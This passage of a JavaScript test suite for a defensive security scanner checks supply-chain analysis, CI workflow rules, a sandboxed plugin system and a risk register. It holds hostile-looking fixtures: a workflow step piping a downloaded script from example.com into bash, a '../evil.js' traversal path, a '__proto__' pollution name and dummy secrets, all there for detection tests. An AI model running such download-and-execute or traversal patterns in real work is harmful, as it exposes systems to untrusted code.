  && supRoundTrip.components.find((c) => c.sourceName === "express")
    .dependencies.some((d) => d.name === "debug")
  && supRoundTrip.components.find((c) => c.sourceName === "express")
    .licenses.includes("MIT"));
const supSpdxImport = tryParseSbomImport("sbom.spdx.json",
  JSON.stringify(supSbom.spdx));
check("supply: SPDX import round-trip",
  supSpdxImport.format === "spdx"
  && supSpdxImport.components.some((c) => c.sourceName === "express"
    && c.pinnedVersion === "4.18.2" && c.licenses.includes("MIT")));
check("supply: non-SBOM JSON is not imported as SBOM",
  tryParseSbomImport("x.json", '{"hello":1}') === null);

// License classification + findings
check("supply: license classification",
  classifyLicense("MIT") === "permissive"
  && classifyLicense("Apache-2.0") === "permissive"
  && classifyLicense("GPL-3.0-only") === "strong-copyleft"
  && classifyLicense("LGPL-2.1") === "weak-copyleft"
  && classifyLicense("MPL-2.0") === "weak-copyleft"
  && classifyLicense("LicenseRef-Proprietary") === "unknown");
const supGpl = analyzeSupplyChain([{ name: "composer.lock", text: JSON.stringify({
  packages: [{ name: "acme/widget", version: "1.0.0", license: ["GPL-3.0-only"],
    dist: { shasum: "e".repeat(40) } }],
}) }]);
check("supply: copyleft flagged POTENTIAL manual review, no legal verdict",
  supGpl.result.findings.some((f) => f.findingId === "SUP-003"
    && f.verification === "POTENTIAL"
    && f.explanation.en.includes("not a legal conclusion")));

// Vulnerability correlation incl. transitive parent path + fixed version
const supStore = new IntelStore();
createIntelApi(supStore).importDataset(JSON.stringify({
  id: "GHSA-jfh8-c2jp-5v3q", aliases: ["CVE-2021-44228"],
  severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H" }],
  affected: [{ package: { ecosystem: "Maven",
      name: "org.apache.logging.log4j:log4j-core" },
    ranges: [{ type: "ECOSYSTEM",
      events: [{ introduced: "2.0-beta9" }, { fixed: "2.15.0" }] }] }],
  database_specific: { cwe_ids: ["CWE-502"] },
}), "OSV fixture");
const supVuln = analyzeSupplyChain([{ name: "build.gradle", text: [
  'implementation "org.springframework.boot:spring-boot-starter-log4j2:2.6.1"',
  'implementation "org.apache.logging.log4j:log4j-core:2.14.1"',
].join("\n") }], supStore);
check("supply: intel match with CVE/CVSS/fixed version evidence",
  supVuln.matches.length === 1
  && supVuln.result.findings.some((f) => f.findingId === "INT-001"
    && f.evidence.includes("CVE-2021-44228")
    && f.evidence.includes("fixed in 2.15.0")
    && f.verification === "CONFIRMED"));
const supFixed = analyzeSupplyChain([{ name: "build.gradle",
  text: 'implementation "org.apache.logging.log4j:log4j-core:2.17.0"' }],
  supStore);
check("supply: fixed version produces no vulnerability finding",
  supFixed.matches.length === 0 && !ids(supFixed.result).includes("INT-001"));

// Integrity + consistency
const supPkgBytes = new TextEncoder().encode("fake package bytes");
const supHashComp = { ...supComp("express"),
  hashes: { sha256: sha256Bytes(supPkgBytes) } };
check("supply: package integrity hash match/mismatch",
  verifyPackageIntegrity(supHashComp, supPkgBytes).match === true
  && verifyPackageIntegrity(supHashComp,
    new TextEncoder().encode("tampered")).match === false
  && verifyPackageIntegrity(supComp("ms"), supPkgBytes) === null);
const supMismatch = analyzeSupplyChain([
  { name: "package.json", text: JSON.stringify(
    { dependencies: { express: "4.17.0" } }) },
  { name: "package-lock.json", text: supLock },
]);
check("supply: manifest/lockfile version mismatch flagged",
  ids(supMismatch.result).includes("SUP-011"));
const supBadHash = analyzeSupplyChain([{ name: "package-lock.json",
  text: JSON.stringify({ lockfileVersion: 3, packages: {
    "": { dependencies: { express: "4.18.2" } },
    "node_modules/express": { version: "4.18.2", license: "MIT",
      integrity: "sha512-not!!base64" },
  } }) }]);
check("supply: malformed integrity hash flagged",
  ids(supBadHash.result).includes("SUP-012"));

// Diff
const supDiff = diffInventories(sup.inventory.components,
  collectSupplyComponents([{ name: "package-lock.json", text: JSON.stringify({
    lockfileVersion: 3, packages: {
      "": { dependencies: { express: "^4.19.0" } },
      "node_modules/express": { version: "4.19.2", license: "MIT" },
      "node_modules/debug": { version: "2.6.9", license: "MIT" },
    } }) }]).components);
check("supply: diff added/removed/upgraded",
  supDiff.upgraded.some((d) => d.after.sourceName === "express")
  && supDiff.removed.some((c) => c.sourceName === "reactt")
  && supDiff.unchanged >= 1);

// Malicious manifest handling
const supProto = analyzeSupplyChain([{ name: "package-lock.json",
  text: '{"lockfileVersion":3,"packages":{"":{"dependencies":{}},' +
    '"node_modules/__proto__":{"version":"1.0.0"},' +
    '"node_modules/express":{"version":"4.18.2","license":"MIT"}}}' }]);
check("supply: __proto__ package name cannot pollute",
  {}.polluted === undefined
  && supProto.inventory.components.every((c) => c.sourceName !== "__proto__"));
throws("supply: oversized file rejected", () =>
  parseLockfile("package-lock.json", "x".repeat(8 * 1024 * 1024 + 1)));
throws("supply: no usable input throws", () =>
  analyzeSupplyChain([{ name: "notes.txt", text: "hello" }]));

// GitHub Actions workflow analysis
const supWorkflowBad = [
  "name: CI", "on:", "  pull_request_target:", "jobs:", "  build:",
  "    runs-on: ubuntu-latest", "    steps:",
  "      - uses: actions/checkout@v4",
  "        with:", "          ref: ${{ github.event.pull_request.head.sha }}",
  "      - run: curl -s https://example.com/install.sh | bash",
  "      - run: echo ${{ secrets.MY_TOKEN }}",
  "",
].join("\n");
const supWf = analyzeWorkflow(".github/workflows/ci.yml", supWorkflowBad);
check("supply: workflow pinning/PR-target/curl-bash/secret rules",
  ["CICD-001", "CICD-003", "CICD-005", "CICD-004", "CICD-006"]
    .every((id) => ids(supWf).includes(id))
  && !JSON.stringify(supWf).includes("MY_TOKEN }}"));
const supWorkflowGood = [
  "name: CI", "on: [push]", "permissions:", "  contents: read",
  "jobs:", "  build:", "    runs-on: ubuntu-latest", "    steps:",
  "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683",
  "      - uses: actions/dependency-review-action@da245166d7d8b9b1c3d0a5e6f7a8b9c0d1e2f3a4",
  "      - run: npm ci", "",
].join("\n");
const supWfGood = analyzeWorkflow(".github/workflows/ci.yml", supWorkflowGood);
check("supply: clean workflow has no CICD findings",
  supWfGood.findings.length === 0);
const supWfWriteAll = analyzeWorkflow(".github/workflows/x.yml",
  "name: X\non: [push]\npermissions: write-all\njobs:\n  b:\n" +
  "    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n");
check("supply: write-all permissions flagged HIGH",
  supWfWriteAll.findings.some((f) => f.findingId === "CICD-002"
    && f.severity === "HIGH"));

// Reports / exports
check("supply: CSV inventory shape",
  inventoryCsv(sup.inventory.components).startsWith("ecosystem,name,version")
  && inventoryCsv(sup.inventory.components).includes('"express"'));
const supMd = supplyReportMarkdown(sup);
check("supply: markdown report has inventory/findings/limitations",
  supMd.includes("## Inventory") && supMd.includes("SUP-005")
  && supMd.includes("not legal advice"));
check("supply: graph helper direct/transitive counts",
  buildGraph(sup.inventory.components).direct.length === 1);

/* ---------------- Phase 20 plugins ---------------- */
const plugManifest = (over = {}) => ({
  id: "com.example.test", name: "Test Plugin", description: "d",
  author: "Tester", version: "1.0.0", category: "security-scanner",
  platforms: ["web", "pwa"], minSafePhoneVersion: "1.0.0",
  sdkVersion: "1.0.0",
  permissions: ["read-input-text", "report-findings"],
  entry: "plugin.js", integrity: "sha256:" + "0".repeat(64),
  license: "MIT", ...over,
});
const plugPkg = (code, over = {}) => {
  const manifest = plugManifest(over);
  manifest.integrity = "sha256:" + pluginCodeHash(code);
  return { manifest, code };
};
const FINDING_CODE = `async function run(input, host) {
  return { findings: [{
    id: "EX-001", category: "test", severity: "HIGH", confidence: 90,
    evidence: "saw: " + (input.text || "(no text)"),
    explanation: { bn: "ব্যাখ্যা", en: "explanation" },
    remediation: { bn: "সমাধান", en: "fix it" },
  }] };
}`;

check("plugins: valid manifest accepted",
  validateManifest(plugManifest()).ok);
check("plugins: bad id rejected",
  validateManifest(plugManifest({ id: "NoDots" })).errors.includes("bad-id"));
check("plugins: unknown permission rejected",
  validateManifest(plugManifest({
    permissions: ["report-findings", "network"],
  })).errors.some((e) => e.startsWith("unknown-permission")));
check("plugins: android-only platform incompatible",
  validateManifest(plugManifest({ platforms: ["android"] }))
    .errors.includes("platform-incompatible"));
check("plugins: sdk major mismatch rejected",
  validateManifest(plugManifest({ sdkVersion: "2.0.0" }))
    .errors.includes("sdk-incompatible"));
check("plugins: host-too-old rejected",
  validateManifest(plugManifest({ minSafePhoneVersion: "9.0.0" }))
    .errors.includes("host-too-old"));
check("plugins: bad semver rejected",
  validateManifest(plugManifest({ version: "1.0" }))
    .errors.includes("bad-version"));
check("plugins: entry traversal rejected",
  validateManifest(plugManifest({ entry: "../evil.js" }))
    .errors.includes("bad-entry"));
check("plugins: semver compare",
  compareSemver("1.2.0", "1.10.0") === -1
  && compareSemver("2.0.0", "2.0.0") === 0);
check("plugins: package integrity ok",
  validatePackage(plugPkg(FINDING_CODE)).ok);
check("plugins: tampered code rejected",
  validatePackage({ ...plugPkg(FINDING_CODE), code: FINDING_CODE + "//x" })
    .errors.includes("integrity-mismatch"));
check("plugins: missing run() rejected",
  validatePackage(plugPkg("const x = 1;")).errors.includes("missing-run-entry"));
check("plugins: malformed package rejected",
  !validatePackage({ manifest: 42, code: 7 }).ok
  && !validatePackage(null).ok);

// Permission gate
const gatedNoText = gatePluginInput(
  plugManifest({ permissions: ["report-findings"] }),
  { text: "secret input", fileName: "a.txt", fileBase64: "AA==" });
check("plugins: undeclared input stripped + denied listed",
  gatedNoText.input.text === undefined
  && gatedNoText.input.fileBase64 === undefined
  && gatedNoText.denied.includes("read-input-text")
  && gatedNoText.denied.includes("read-input-file"));
check("plugins: declared input delivered",
  gatePluginInput(plugManifest(), { text: "hi" }).input.text === "hi");

// Output validation + redaction + cap
const outCheck = validatePluginOutput(plugManifest(), { findings: [
  { id: "EX-001", category: "c", severity: "HIGH", confidence: 90,
    evidence: "password=hunter2secretvalue",
    explanation: "e", remediation: "r" },
  { id: "bad id", category: "c", severity: "HIGH", confidence: 90,
    evidence: "x", explanation: "e", remediation: "r" },
  { id: "EX-002", category: "c", severity: "WHATEVER", confidence: 90,
    evidence: "x", explanation: "e", remediation: "r" },
] });
check("plugins: invalid findings dropped, valid kept",
  outCheck.result.findings.length === 1 && outCheck.dropped === 2);
check("plugins: evidence secret redacted + scanner forced",
  !outCheck.result.findings[0].evidence.includes("hunter2")
  && outCheck.result.scannerId === "com.example.test");
const manyFindings = Array.from({ length: 250 }, (_, i) => ({
  id: "EX-001", category: "c", severity: "LOW", confidence: 50,
  evidence: "e" + i, explanation: "e", remediation: "r",
}));
check("plugins: finding count capped at 200",
  validatePluginOutput(plugManifest(), manyFindings)
    .result.findings.length === 200);

// Signature: real Ed25519 via WebCrypto
{
  const pkg = plugPkg(FINDING_CODE);
  check("plugins: unsigned status",
    await verifyPackageSignature(pkg.manifest) === "unsigned");
  const pair = await crypto.subtle.generateKey(
    { name: "Ed25519" }, true, ["sign", "verify"]);
  const payload = new TextEncoder().encode(
    canonicalSignaturePayload(pkg.manifest));
  const sig = await crypto.subtle.sign({ name: "Ed25519" }, pair.privateKey, payload);
  const rawKey = await crypto.subtle.exportKey("raw", pair.publicKey);
  const b64 = (buf) => Buffer.from(buf).toString("base64");
  const signed = { ...pkg.manifest,
    signature: b64(sig), publicKey: b64(rawKey) };
  check("plugins: Ed25519 signature verified",
    await verifyPackageSignature(signed) === "verified");
  check("plugins: tampered version signature invalid",
    await verifyPackageSignature({ ...signed, version: "9.9.9" }) === "invalid");
}

// Store lifecycle
{
  const store = new PluginStore();
  const pkg = plugPkg(FINDING_CODE);
  let reviewBlocked = false;
  try {
    store.install(pkg, { permissionReviewConfirmed: false, signatureStatus: "unsigned" });
  } catch { reviewBlocked = true; }
  check("plugins: install without review refused", reviewBlocked);
  store.install(pkg, { permissionReviewConfirmed: true, signatureStatus: "unsigned" });
  check("plugins: installed + enabled",
    store.get("com.example.test")?.enabled === true);
  store.setEnabled("com.example.test", false);
  check("plugins: disable works",
    store.get("com.example.test")?.enabled === false);
  store.setEnabled("com.example.test", true);
  // Update with permission expansion blocked without review.
  const v2 = plugPkg(FINDING_CODE, {
    version: "1.1.0",
    permissions: ["read-input-text", "report-findings", "storage-own"],
  });
  let expansionBlocked = false;
  try {
    store.update(v2, { permissionReviewConfirmed: false, signatureStatus: "unsigned" });
  } catch (e) {
    expansionBlocked = String(e.message).includes("permission-expansion");
  }
  check("plugins: permission-expanding update blocked", expansionBlocked);
  store.update(v2, { permissionReviewConfirmed: true, signatureStatus: "unsigned" });
  check("plugins: update applied after review",
    store.get("com.example.test")?.manifest.version === "1.1.0");
  store.rollback("com.example.test");
  check("plugins: rollback restores previous version",
    store.get("com.example.test")?.manifest.version === "1.0.0");
  check("plugins: update check vs local catalog",
    store.checkUpdates([plugManifest({ version: "2.0.0" })]).length === 1);
  // Dependency validation
  let depBlocked = false;
  try {
    store.install(
      plugPkg(FINDING_CODE, { id: "com.example.dep",
        dependencies: [{ id: "com.example.missing" }] }),
      { permissionReviewConfirmed: true, signatureStatus: "unsigned" });
  } catch { depBlocked = true; }
  check("plugins: missing dependency refused", depBlocked);
  // Serialize/deserialize round-trip; tampered storage dropped.
  const restored = PluginStore.deserialize(store.serialize());
  check("plugins: store round-trip",
    restored.get("com.example.test")?.manifest.version === "1.0.0");
  const tampered = JSON.parse(store.serialize());
  tampered.installed[0].code += "//evil";
  check("plugins: tampered stored plugin dropped",
    PluginStore.deserialize(JSON.stringify(tampered))
      .get("com.example.test") === undefined);
  store.remove("com.example.test");
  check("plugins: remove works", store.get("com.example.test") === undefined);
  check("plugins: security events logged", store.events.length >= 5);
}

// Worker sandbox via Node worker_threads harness (real isolation
// thread; browser Worker itself is not exercised in Node).
const nodeWorkerFactory = (source) => {
  const shim = "const { parentPort } = require('node:worker_threads');"
    + "globalThis.self = globalThis;"
    + "self.postMessage = (m) => parentPort.postMessage(m);"
    + "parentPort.on('message', (d) => {"
    + " if (self.onmessage) self.onmessage({ data: d }); });\n";
  const worker = new NodeWorker(shim + source, { eval: true });
  const like = {
    postMessage: (m) => worker.postMessage(m),
    terminate: () => { void worker.terminate(); },
    onmessage: null, onerror: null,
  };
  worker.on("message", (data) => like.onmessage?.({ data }));
  worker.on("error", (err) => like.onerror?.(err));
  return like;
};
{
  const run = runPluginPackage(plugPkg(FINDING_CODE), { text: "hello" },
    { createWorker: nodeWorkerFactory, timeoutMs: 5000 });
  const { result } = await run.promise;
  check("plugins: worker run returns validated findings",
    result.findings.length === 1
    && result.findings[0].evidence.includes("hello"));
}
{
  const probe = `async function run(input, host) {
    let fetchResult = "not-tried";
    try { await fetch("https://example.com"); fetchResult = "fetched"; }
    catch (e) { fetchResult = "blocked"; }
    return { findings: [{
      id: "EX-001", category: "probe", severity: "INFO", confidence: 100,
      evidence: [fetchResult, typeof document, typeof process,
        typeof require, typeof XMLHttpRequest].join("|"),
      explanation: "e", remediation: "r" }] };
  }`;
  const { result } = await runPluginPackage(plugPkg(probe), {},
    { createWorker: nodeWorkerFactory, timeoutMs: 5000 }).promise;
  // fetch blocked + no DOM. (process/require exist only in the Node
  // worker_threads harness, never in a browser Worker.)
  check("plugins: sandbox blocks fetch, no DOM",
    result.findings[0].evidence.startsWith("blocked|undefined|"));
}
{
  const loop = "async function run() { while (true) {} }";
  let timedOut = false;
  try {
    await runPluginPackage(plugPkg(loop), {},
      { createWorker: nodeWorkerFactory, timeoutMs: 600 }).promise;
  } catch (e) { timedOut = e.message === "plugin-timeout"; }
  check("plugins: infinite loop killed by timeout", timedOut);
}
{
  const storeCode = `async function run(input, host) {
    await host.storageSet("k", "v1");
    const value = await host.storageGet("k");
    return { findings: [{
      id: "EX-001", category: "storage", severity: "INFO", confidence: 100,
      evidence: "stored=" + value, explanation: "e", remediation: "r" }] };
  }`;
  const backing = new Map();
  const storage = {
    get: (k) => backing.get(k) ?? null,
    set: (k, v) => backing.set(k, v),
  };
  const withPerm = plugPkg(storeCode, {
    permissions: ["report-findings", "storage-own"] });
  const okRun = await runPluginPackage(withPerm, {},
    { createWorker: nodeWorkerFactory, storage, timeoutMs: 5000 }).promise;
  check("plugins: storage-own permission allows own storage",
    okRun.result.findings[0].evidence === "stored=v1");
  const noPerm = plugPkg(storeCode, { permissions: ["report-findings"] });
  const deniedRun = await runPluginPackage(noPerm, {},
    { createWorker: nodeWorkerFactory, storage, timeoutMs: 5000 }).promise;
  check("plugins: storage denied without permission",
    deniedRun.result.findings[0].evidence === "stored=null");
}
check("plugins: worker source removes network APIs",
  buildPluginWorkerSource("async function run(){}")
    .includes('"fetch", "XMLHttpRequest", "WebSocket"'));

// First-party plugins: real findings + clean input
check("plugins: five first-party plugins in catalog",
  firstPartyCatalog().length === 5
  && FIRST_PARTY_PLUGINS.every((p) => validateManifest(p.manifest).ok));
{
  const weak = await runFirstPartyPlugin("bd.safephone.headers",
    { text: "HTTP/2 200\ncontent-type: text/html" });
  check("plugins: headers plugin flags missing HSTS",
    weak.result.findings.some((f) => f.findingId === "HDR-001"));
  const strong = await runFirstPartyPlugin("bd.safephone.headers", {
    text: [
      "strict-transport-security: max-age=31536000; includeSubDomains",
      "content-security-policy: default-src 'self'; frame-ancestors 'none'; base-uri 'none'; object-src 'none'",
      "x-content-type-options: nosniff",
      "referrer-policy: strict-origin-when-cross-origin",
      "permissions-policy: camera=(), microphone=()",
      "cross-origin-opener-policy: same-origin",
      "cross-origin-resource-policy: same-origin",
      "cache-control: private, no-store",
    ].join("\n"),
  });
  check("plugins: headers plugin clean input no findings",
    strong.result.findings.length === 0);
}
{
  const hashRun = await runFirstPartyPlugin("bd.safephone.hash",
    { text: "abc", config: { expectedHash: "0".repeat(64) } });
  check("plugins: hash plugin mismatch + known sha256",
    hashRun.result.findings.some((f) => f.findingId === "HASH-001")
    && hashRun.result.details.sha256.startsWith("ba7816bf"));
  const hashOk = await runFirstPartyPlugin("bd.safephone.hash", {
    text: "abc",
    config: { expectedHash:
      "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad" },
  });
  check("plugins: hash plugin match no findings",
    hashOk.result.findings.length === 0
    && hashOk.result.details.verdict === "match");
}
{
  const b64url = (o) => Buffer.from(JSON.stringify(o))
    .toString("base64url");
  const noneJwt = `${b64url({ alg: "none" })}.${b64url({ sub: "1" })}.`;
  const jwtRun = await runFirstPartyPlugin("bd.safephone.jwt",
    { text: noneJwt });
  check("plugins: jwt plugin flags alg=none",
    jwtRun.result.findings.some((f) => f.findingId === "JWT-001"));
  const goodJwt = `${b64url({ alg: "RS256", typ: "JWT", kid: "k1" })}.${b64url({
    sub: "1", exp: Math.floor(Date.now() / 1000) + 3600,
    iat: Math.floor(Date.now() / 1000),
    iss: "https://issuer.example", aud: "api",
  })}.signaturepart`;
  const jwtOk = await runFirstPartyPlugin("bd.safephone.jwt",
    { text: goodJwt });
  check("plugins: jwt plugin clean token no findings",
    jwtOk.result.findings.length === 0);
}
{
  const secretRun = await runFirstPartyPlugin("bd.safephone.secrets",
    { text: 'const api_key = "sk-live-1234567890abcdef";',
      config: { fileName: "app.js" } });
  check("plugins: secret plugin flags hardcoded secret, value hidden",
    secretRun.result.findings.length >= 1
    && !JSON.stringify(secretRun.result).includes("sk-live-1234567890"));
  const cleanRun = await runFirstPartyPlugin("bd.safephone.secrets",
    { text: "const x = process.env.API_KEY;",
      config: { fileName: "app.js" } });
  check("plugins: secret plugin clean code no findings",
    cleanRun.result.findings.length === 0);
}
{
  const depRun = await runFirstPartyPlugin("bd.safephone.dependency-risk", {
    text: JSON.stringify({ name: "x", lockfileVersion: 3, packages: {
      "": { name: "x", dependencies: { expres: "^4.0.0" } },
      "node_modules/expres": { version: "4.0.0" },
    } }),
    config: { fileName: "package-lock.json" },
  });
  check("plugins: dependency plugin flags typosquat indicator",
    depRun.result.findings.some((f) => f.findingId === "SUP-005"));
}


/* Phase 21 — Risk & Compliance Center */
{
  const finding = (over = {}) => ({
    findingId: "HDR-001", scannerId: "web-headers", category: "http-header",
    severity: "HIGH", confidence: 90,
    reference: { kind: "header", value: "https://example.com" },
    evidence: "missing strict-transport-security",
    explanation: { bn: "ব্যাখ্যা", en: "Missing HSTS" },
    remediation: { bn: "ঠিক করুন", en: "Add HSTS header" },
    engineVersion: "2.0.0", ...over,
  });
  const result = (findings) => ({
    schemaVersion: "1.0.0", scannerId: "web-headers",
    engineVersion: "2.0.0", findings,
  });

  const store = new RiskStore();
  const asset = store.addAsset("admin", {
    name: "Main site", type: "website", owner: "MD",
    environment: "production", importance: "critical", exposure: "internet",
  });
  check("risk: asset added manually", store.assets.length === 1 && asset.id.startsWith("asset-"));
  throws("risk: viewer cannot add asset",
    () => store.addAsset("viewer", { name: "x", type: "website" }));

  const first = store.ingest("analyst", [result([finding()])],
    { assetId: asset.id, sourceLabel: "session" });
  check("risk: ingest adds finding", first.added === 1 && store.entries.length === 1);
  const again = store.ingest("analyst", [result([finding(), finding()])],
    { assetId: asset.id, sourceLabel: "session" });
  check("risk: dedup counts once with occurrences",
    again.added === 0 && again.duplicates === 2
    && store.entries.length === 1 && store.entries[0].occurrences === 3);
  const bad = store.ingest("analyst", [result([{ nope: true }, finding({
    findingId: "HDR-003", evidence: "missing CSP",
  })])], { assetId: asset.id });
  check("risk: malformed finding rejected, valid kept",
    bad.rejected === 1 && bad.added === 1 && store.entries.length === 2);
  throws("risk: viewer cannot import",
    () => store.ingest("viewer", [result([finding()])]));
  throws("risk: invalid JSON import throws",
    () => store.importJson("admin", "{not json"));
  throws("risk: unknown asset import throws",
    () => store.ingest("admin", [result([finding()])], { assetId: "asset-nope" }));

  const entry = store.entries[0];
  const scored = riskScore(entry, asset);
  check("risk: score factor breakdown sums to score",
    scored.factors.reduce((n, f) => n + f.points, 0) === scored.score
    && scored.score >= 60 && scored.score <= 79 && scored.band === "P2-high");
  check("risk: no intel evidence means zero exploitation points",
    scored.factors.find((f) => f.factor === "exploitation-evidence").points === 0);

  const kevStore = new RiskStore();
  kevStore.ingest("admin", [result([finding({
    findingId: "INT-001", category: "dependency", severity: "CRITICAL",
    confidence: 100, reference: { kind: "package", value: "log4j-core@2.14.1" },
    evidence: "CVE-2021-44228 matched",
    intel: { cveId: "CVE-2021-44228", cvssScore: 10, knownExploited: true, dataset: "KEV" },
  })])]);
  const kevScore = riskScore(kevStore.entries[0]);
  check("risk: KEV evidence raises score within band cap",
    kevScore.factors.find((f) => f.factor === "exploitation-evidence").points === 8
    && kevScore.score <= 99 && kevScore.band === "P1-critical");
  check("risk: mapping includes OWASP/CIS/NIST/ISO + CWE/ATT&CK where defensible",
    controlsForFinding(entry.finding).includes("A05:2021")
    && controlsForFinding(entry.finding).includes("CIS-4")
    && controlsForFinding(entry.finding).includes("PR.PS")
    && controlsForFinding(entry.finding).includes("ISO-8.9")
    && attackForFinding(kevStore.entries[0].finding).startsWith("T1190"));

  check("risk: framework catalogs complete/subset-labelled",
    FRAMEWORKS.find((f) => f.id === "owasp-top10").controls.length === 10
    && FRAMEWORKS.find((f) => f.id === "owasp-api-top10").controls.length === 10
    && FRAMEWORKS.find((f) => f.id === "cis-v8").controls.length === 18
    && FRAMEWORKS.find((f) => f.id === "owasp-asvs").subset === true
    && FRAMEWORKS.find((f) => f.id === "iso-27001").subset === true);

  check("risk: open mapped finding makes control non-compliant",
    store.controlStatus("A05:2021").status === "non-compliant");
  check("risk: missing evidence is not-assessed, never compliant",
    store.controlStatus("A04:2021").status === "not-assessed");
  throws("risk: compliant assessment requires evidence",
    () => store.assessControl("admin",
      { controlId: "A04:2021", status: "compliant", evidence: "" }));
  store.assessControl("analyst", {
    controlId: "A04:2021", status: "compliant",
    evidence: "Design review notes 2026-12-23, threat model attached in case file",
  });
  check("risk: manual compliant with evidence and no open findings",
    store.controlStatus("A04:2021").status === "compliant");
  store.assessControl("admin", {
    controlId: "A05:2021", status: "compliant",
    evidence: "Claimed fixed",
  });
  check("risk: open finding overrides manual compliant claim",
    store.controlStatus("A05:2021").status === "non-compliant");
  throws("risk: viewer cannot assess compliance",
    () => store.assessControl("viewer",
      { controlId: "A04:2021", status: "compliant", evidence: "x" }));

  const task = store.createTask("analyst", entry.id, { owner: "MD" });
  check("risk: task created with SLA target date",
    task.targetDate > new Date().toISOString().slice(0, 10)
    && task.priority === scored.score);
  store.updateTask("analyst", task.id, { status: "in-progress" });
  check("risk: task status mirrors entry status",
    store.entryById(entry.id).status === "in-progress");
  throws("risk: accepted-risk requires explanation",
    () => store.updateTask("admin", task.id, { status: "accepted-risk" }));
  throws("risk: analyst cannot accept risk",
    () => store.updateTask("analyst", task.id,
      { status: "accepted-risk", reason: "business decision" }));
  store.updateTask("admin", task.id,
    { status: "accepted-risk", reason: "Compensating WAF rule; review next assessment" });
  check("risk: admin accepted-risk with explanation recorded",
    store.entryById(entry.id).status === "accepted-risk"
    && store.entryById(entry.id).statusReason.includes("WAF"));
  check("risk: accepted-risk only makes control partially-compliant",
    store.controlStatus("V14.4.1").status === "partially-compliant"
    || store.controlStatus("A05:2021").status === "non-compliant");
  throws("risk: false-positive requires reason",
    () => store.setEntryStatus("admin", store.entries[1].id, "false-positive"));

  const overdueStore = new RiskStore();
  overdueStore.ingest("admin", [result([finding()])]);
  const oldTask = overdueStore.createTask("admin",
    overdueStore.entries[0].id, { targetDate: "2020-01-01" });
  check("risk: overdue task detected",
    overdueStore.overdueTasks().some((t) => t.id === oldTask.id));
  overdueStore.updateTask("admin", oldTask.id, { status: "resolved" });
  check("risk: resolved task no longer overdue",
    overdueStore.overdueTasks().length === 0);
  overdueStore.ingest("admin", [result([finding()])]);
  check("risk: resolved finding seen again reopens",
    overdueStore.entries[0].status === "open");

  check("risk: role permission matrix",
    canPerform("admin", "accept-risk") && !canPerform("analyst", "accept-risk")
    && canPerform("analyst", "import") && !canPerform("viewer", "export")
    && canPerform("viewer", "view"));
  throws("risk: analyst cannot change policies",
    () => store.updatePolicies("analyst", { retentionDays: 30 }));
  store.updatePolicies("admin", { slaDays: { ...store.policies.slaDays, CRITICAL: 3 } });
  check("risk: admin policy update applies", store.policies.slaDays.CRITICAL === 3);

  const snap = store.takeSnapshot("analyst");
  check("risk: snapshot records real counts",
    snap.totalEntries === store.entries.length && snap.acceptedRisk === 1);
  check("risk: audit history ordered and complete",
    store.audit.length >= 5
    && store.audit.every((a, i) => i === 0 || a.at >= store.audit[i - 1].at));

  const md = riskReportMarkdown(store, "enterprise");
  check("risk: markdown report has methodology, limitations, no certification claim",
    md.includes("Methodology") && md.includes("not formal compliance")
    && md.includes("Not Assessed") && !md.includes("certified compliant"));
  const gapMd = riskReportMarkdown(store, "compliance-gap");
  check("risk: compliance gap report lists gaps",
    gapMd.includes("Compliance overview") && gapMd.includes("GAP A05:2021"));
  const json = riskReportData(store, "executive");
  check("risk: JSON report shape with factors and timestamps",
    json.report === "executive" && json.generatedAt && json.methodology
    && Array.isArray(json.findings) && json.findings[0].factors.length >= 5);
  for (const kind of RISK_REPORT_KINDS) {
    check(`risk: report kind ${kind} generates`,
      riskReportMarkdown(store, kind).length > 200);
  }

  const secretStore = new RiskStore();
  secretStore.ingest("admin", [result([finding({
    findingId: "SEC-001", category: "hardcoded-secret",
    evidence: "api_key = \"supersecretvalue123\"",
    reference: { kind: "source", value: "app.js", line: 3 },
  })])]);
  check("risk: secret evidence redacted in register and report",
    !JSON.stringify(secretStore.entries).includes("supersecretvalue123")
    && !riskReportMarkdown(secretStore, "technical").includes("supersecretvalue123"));

  const restored = RiskStore.deserialize(store.serialize());
  check("risk: serialize/deserialize round-trip",
    restored.entries.length === store.entries.length
    && restored.assets.length === 1
    && restored.controlStatus("A04:2021").status === "compliant");
  check("risk: corrupt stored data yields empty store, no crash",
    RiskStore.deserialize("{broken").entries.length === 0);
  check("risk: asset posture from real findings",
    store.assetPosture(asset.id).total === 2);
}

/* Phase 22 regression: Cargo.toml sections + Gradle platform() */
{
  const cargo = parseManifest("Cargo.toml", [
    "[package]", 'name = "demo"', 'version = "1.0.0"',
    'description = "not a dependency"', 'license = "MIT"',
    "[dependencies]", 'serde = "1.0"', 'tokio = { version = "1.35" }',
    "[dev-dependencies]", 'criterion = "0.5"',
    "[profile.release]", 'panic = "unwind"',
  ].join("\n"));
  check("phase22: Cargo.toml only dependency sections parsed",
    cargo.map((d) => d.name).join(",") === "serde,tokio,criterion");
  const gradle = parseManifest("build.gradle.kts", [
    'implementation(platform("androidx.compose:compose-bom:2024.12.01"))',
    'implementation("androidx.core:core-ktx:1.13.1")',
  ].join("\n"));
  check("phase22: Gradle platform() BOM dependency parsed",
    gradle.length === 2 && gradle[0].name === "androidx.compose:compose-bom");
  check("phase22: typosquat bounded distance still detects",
    typosquatCandidate("npm", "expres") === "express"
    && typosquatCandidate("npm", "totally-unrelated-pkg") === null
    && typosquatCandidate("npm", "react_dom") === "react-dom");
}

/* Phase 23: security research & continuous validation */
{
  const catalog = builtinRuleCatalog();
  check("research: builtin catalog real counts",
    catalog.find((f) => f.family === "HDR").count === 37
    && catalog.find((f) => f.family === "SRC").count >= 90
    && catalog.reduce((n, f) => n + f.count, 0) > 180);

  const store = new ResearchStore();
  throws("research: viewer cannot create project",
    () => store.createProject("viewer", "Nope"));
  const project = store.createProject("analyst", "Lab A", "test");
  const other = store.createProject("admin", "Lab B");
  check("research: projects isolated by id",
    store.project(project.id).name === "Lab A"
    && store.project(other.id).rules.length === 0);

  const hstsRule = {
    id: "CUSTOM-001", version: "1.0.0", title: "Missing HSTS",
    description: "No Strict-Transport-Security", category: "http",
    severity: "MEDIUM", confidence: 80,
    condition: { field: "header", name: "strict-transport-security", op: "absent" },
    evidenceRequirement: "response headers", falsePositiveNotes: "local http",
    remediation: "Add HSTS", cwe: "CWE-319",
  };
